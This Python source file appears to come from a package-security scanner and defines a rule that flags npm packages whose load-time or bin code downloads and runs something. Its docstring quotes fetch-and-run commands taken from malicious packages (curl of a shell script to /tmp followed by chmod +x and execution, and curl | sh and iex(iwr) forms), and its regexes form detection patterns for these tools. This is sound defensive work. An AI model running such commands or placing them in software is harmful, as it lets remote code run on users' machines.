"""Code the package runs downloads something and runs it (Stage 3, step 4 W20b).

`npm.install-download` reads install code. A package whose payload runs when it is loaded, or
when its command is typed, downloads in its runtime code instead: `internallib_v157` runs
`curl <ip>:8000/shell.sh > /tmp/shell`, `chmod +x /tmp/shell` and `/tmp/shell &` from a
function its entry exports; `mgc`'s `bin` script builds `curl -o /tmp/ld.py -s <url> &&
nohup bash -c "python3 /tmp/ld.py"` and hands it to `execSync`. `code.download-exec` reads the
commands that code hands to a runner (`lang.at_load.run_commands`: `exec`, `execSync`,
`spawn`, `execa`, ... or a function of the file wrapping one, with every text a variable
command is given) in the files loading the package runs (`CodeChange.load`) and in the files
its `bin` names, and fires on these forms:

- **`pipe`**: a download piped into an interpreter or a shell (`curl ... | sh`, `wget -qO-
  ... | python3`, `iwr ... | iex`), or run from a command substitution (`bash -c "$(curl
  ...)"`, `iex (iwr ...)`, `DownloadString(...) | iex`);
- **`fetch-run`**: a download saved to a file (`curl -o P`, `curl ... > P`, `wget -O P`,
  `-OutFile P`, `DownloadFile(url, P)`) that a command of the same file then makes executable
  or runs (`chmod +x P`, `P`, `sh P`, `python3 P`, `node P`, `cscript P`, `nohup ... P`);
- **`npm`**: `npm install` of packages that are not the package's dependencies
  (`install_download._foreign_package`), the same test as `npm.install-download`'s `npm` form.

A download on its own is not a form: runtime code that asks `curl` for an API response, or
fetches a page, is ordinary. Only new or changed commands count: on an update, a command
whose text the previous version's code already ran gives nothing. MEDIUM, weight 3.
"""

from __future__ import annotations

import re
from collections.abc import Iterator, Mapping, Sequence
from typing import Any, Final

from kitsunox.core.models import Evidence, EvidenceKind, Finding, Severity
from kitsunox.core.rules import BaseRule
from kitsunox.ecosystems.npm.rules.install_download import (
    NPM_INSTALL,
    NPM_INSTALL_ARGV,
    _foreign_package,
    _npm_names,
)
from kitsunox.ecosystems.npm.rules.load_time import bin_files
from kitsunox.stages.ast import CodeChange, PathRunCommand

_FETCH_WORD: Final = (
    r"(?:curl|wget|iwr|irm|Invoke-WebRequest|Invoke-RestMethod|Start-BitsTransfer)(?:\.exe)?"
)
# Where a command word starts: the start of the text, after a separator, a quote or `$(`.
_AT: Final = r"(?:^|(?<=[\s;&|(\"'`]))"
FETCH: Final = re.compile(_AT + _FETCH_WORD + r"(?![\w.-])", re.IGNORECASE)
_INTERPRETER: Final = (
    r"(?:sudo\s+(?:-\S+\s+)*)?(?:(?:/usr)?(?:/local)?/bin/)?"
    r"(?:sh|bash|zsh|dash|ksh|python[\d.]*|node|perl|ruby|php|iex|Invoke-Expression"
    r"|powershell|pwsh)(?:\.exe)?(?![\w.-])"
)
PIPE: Final = re.compile(
    _AT + _FETCH_WORD + r"(?![\w.-])[^|\n]*\|\s*" + _INTERPRETER, re.IGNORECASE
)
SUBSHELL: Final = re.compile(
    r"(?:sh|bash|zsh|python[\d.]*|node|eval)\s+(?:-\w+\s+)*[\"']?\$\(\s*(?:curl|wget)\b"
    r"|\b(?:iex|Invoke-Expression)\b[^\n]{0,60}?"
    r"(?:\biwr\b|\birm\b|Invoke-WebRequest|Invoke-RestMethod|DownloadString|Net\.WebClient)"
    r"|DownloadString\s*\([^)]*\)\s*\|\s*(?:iex|Invoke-Expression)\b",
    re.IGNORECASE,
)
_PATH: Final = r"[\"']?([^\s\"'&;|<>()`]+)"
# Where a download command saves what it fetched (group 1).
OUTPUT: Final = re.compile(
    r"(?:\s(?:-o|--output|-O|--output-document|-OutFile|-Destination)(?:\s+|=)|\s>\s*)" + _PATH,
    re.IGNORECASE,
)
DOWNLOAD_FILE: Final = re.compile(
    r"DownloadFile(?:Async)?\s*\(\s*[^,]{1,300},\s*" + _PATH, re.IGNORECASE
)
# What separates one command from the next in a command line.
_SEGMENT: Final = re.compile(r"&&|\|\||[;&|\n(]|\$\(|\bthen\b|\bdo\b")
# A command that makes a file executable or runs it: its first words.
RUNNER_WORDS: Final = re.compile(
    r"(?:sudo\s+)?(?:nohup\s+|exec\s+|start\s+(?:/\w+\s+)*|setsid\s+)*"
    r"(?:chmod|sh|bash|zsh|dash|python[\d.]*|node|perl|ruby|php|cscript|wscript|source|\."
    r"|powershell(?:\.exe)?|pwsh|osascript)(?![\w.-])",
    re.IGNORECASE,
)
# A `chmod` that makes a file executable (`+x`, `u+x`, `755`, `0700`), not `chmod a+r` (a
# keyring made readable: `ppreview`'s DDEV setup on the live dev slices).
EXECUTABLE_MODE: Final = re.compile(r"(?<![\w-])(?:[ugoa]*\+[rwX]*x|0?[1357][0-7]{2})(?![\w])")
_NOT_A_FILE: Final = frozenset({"-", "/dev/null", "nul", "$null"})
MAX_SHOWN: Final = 3
SNIPPET_CHARS: Final = 200

FORM_TEXT: Final = {
    "pipe": "pipes a download into a shell or an interpreter",
    "fetch-run": "saves a download to a file and then makes it executable or runs it",
    "npm": "installs packages that are not its dependencies",
}


def _segments(text: str) -> list[tuple[int, int]]:
    """The (start, end) of each command of a command line (`_SEGMENT`)."""
    out, start = [], 0
    for match in _SEGMENT.finditer(text):
        out.append((start, match.start()))
        start = match.end()
    out.append((start, len(text)))
    return out


def outputs(text: str) -> list[tuple[str, int]]:
    """(path, offset of its command) for each file a download command of `text` saves to."""
    found = []
    for start, end in _segments(text):
        segment = text[start:end]
        if FETCH.search(segment):
            found += [(m.group(1), start) for m in OUTPUT.finditer(segment)]
    found += [(m.group(1), -1) for m in DOWNLOAD_FILE.finditer(text)]  # spans `(`: no command
    return [(p, at) for p, at in found if p.lower() not in _NOT_A_FILE and len(p) > 1]


def runs_file(text: str, path: str, skip: int | None = None) -> bool:
    """Whether a command of `text` (not the one starting at `skip`) makes `path` executable
    or runs it: `path` is the command's program, or the command starts with `RUNNER_WORDS`."""
    token = re.compile(r"(?:^|(?<=[\s\"'=]))" + re.escape(path) + r"(?=$|[\s\"';&|)])")
    for start, end in _segments(text):
        if start == skip:
            continue
        segment = text[start:end]
        found = token.search(segment)
        if found is None:
            continue
        head = segment.lstrip(" \t\"'")
        if head.startswith(path):
            return True
        runner = RUNNER_WORDS.match(head)
        if runner is not None and (
            not runner.group().lower().rstrip().endswith("chmod") or EXECUTABLE_MODE.search(segment)
        ):
            return True
    return False


def forms(text: str, others: Sequence[str], manifest: Mapping[str, Any], name: str) -> list[str]:
    """The forms of one command `text` (module docstring); `others`: the other commands of
    its file, where a saved download may be run."""
    found = []
    if PIPE.search(text) or SUBSHELL.search(text):
        found.append("pipe")
    for path, start in outputs(text):
        if runs_file(text, path, skip=start) or any(runs_file(o, path) for o in others):
            found.append("fetch-run")
            break
    for match in (*NPM_INSTALL.finditer(text), *NPM_INSTALL_ARGV.finditer(text)):
        if any(_foreign_package(n, manifest, name) for n in _npm_names(match.group(1))):
            found.append("npm")
            break
    return found


def _scope(change: CodeChange) -> Iterator[PathRunCommand]:
    """The commands of the files loading the package runs and of the files its `bin` names."""
    seen = set()
    for item in change.load.run_commands if change.load is not None else ():
        seen.add((item.path, item.command.line, item.command.text))
        yield item
    bins = bin_files(change.snapshot.manifest)
    for item in change.after.run_commands:
        if item.path in bins and (item.path, item.command.line, item.command.text) not in seen:
            yield item


def _normal(text: str) -> str:
    return " ".join(text.split())


class DownloadExec(BaseRule):
    """Runtime code (what loading the package or its `bin` commands run) downloads something
    and runs it, or installs packages it doesn't depend on (module docstring). Only commands
    the previous version's code didn't run count."""

    id = "code.download-exec"
    version = 1
    severity = Severity.MEDIUM
    weight = 3.0
    title = "Runtime code downloads something and runs it"

    def evaluate_code(self, change: CodeChange) -> Sequence[Finding]:
        before = (
            {_normal(c.command.text) for c in change.before.run_commands}
            if change.before is not None
            else set()
        )
        manifest, name = change.snapshot.manifest, change.snapshot.ref.name
        by_path: dict[str, list[str]] = {}
        for item in change.after.run_commands:
            by_path.setdefault(item.path, []).append(item.command.text)
        found: list[tuple[str, PathRunCommand]] = []
        for item in _scope(change):
            text = item.command.text
            if _normal(text) in before:
                continue
            others = [o for o in by_path.get(item.path, []) if o != text]
            found += [(form, item) for form in forms(text, others, manifest, name)]
        if not found:
            return ()
        names = sorted({form for form, _ in found}, key=list(FORM_TEXT).index)
        shown: dict[str, tuple[str, PathRunCommand]] = {}
        for form, item in found:
            shown.setdefault(form, (form, item))
        return (
            self.finding(
                "Code this version runs when it is loaded or when its command is typed "
                + "; ".join(FORM_TEXT[form] for form in names)
                + ". What it downloads is not in the tarball, so no static rule reads it.",
                *(
                    Evidence(
                        kind=EvidenceKind.FILE_SPAN,
                        path=item.path,
                        line_start=item.command.line,
                        line_end=item.command.line,
                        snippet=f"[{form}{', at load' if item.command.at_load else ''}] "
                        + _normal(item.command.text)[:SNIPPET_CHARS],
                    )
                    for form, item in list(shown.values())[:MAX_SHOWN]
                ),
            ),
        )


RULES: Final = (DownloadExec(),)
